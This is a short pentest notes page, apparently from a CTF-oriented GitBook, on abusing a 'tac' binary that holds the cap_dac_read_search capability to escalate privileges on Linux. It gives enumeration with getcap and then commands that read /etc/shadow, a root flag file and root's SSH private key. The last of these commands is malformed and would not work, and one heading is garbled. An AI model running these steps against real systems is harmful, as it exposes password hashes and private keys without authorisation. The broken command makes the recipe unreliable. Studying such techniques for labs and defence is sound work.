---
title: "tac Capabilities Abuse | Linux Privilege Escalation"
description: >-
  Capabilities (tac) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: spinner
layout:
  title:
    visible: true
---

# tac Capabilities

## What It Is

Linux capabilities split root privileges into granular rights that can be assigned to binaries. Dangerous capabilities such as `cap_setuid+ep`, `cap_dac_read_search+ep`, or file write capabilities can bypass normal user restrictions. This specific page focuses on **Capabilities (tac)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
getcap -r / 2>/dev/null
```

## Examples

We list files with specific capabilities:

```bash
getcap -r / 2>/dev/null
```

We identify that **tac** has the `cap_dac_read_search+ei` capability:

<figure><img src="../../.gitbook/assets/image (2854).png" alt=""><figcaption></figcaption></figure>

#### Tap operation to play protected files

The `tac` command (inverse of `cat`) allows us to read the files by inverting their content.

```bash
tac /etc/shadow
```

<figure><img src="../../.gitbook/assets/image (2855).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

**Read the root.txt flag**

```bash
tac /root/root.txt | tac
```

<figure><img src="../../.gitbook/assets/image (2857).png" alt="" width="545"><figcaption></figcaption></figure>

**Recovery of SSH root key**

```bash
/usr/bin/tac | /root/.ssh/id_rsa | /usr/bin/tac
```
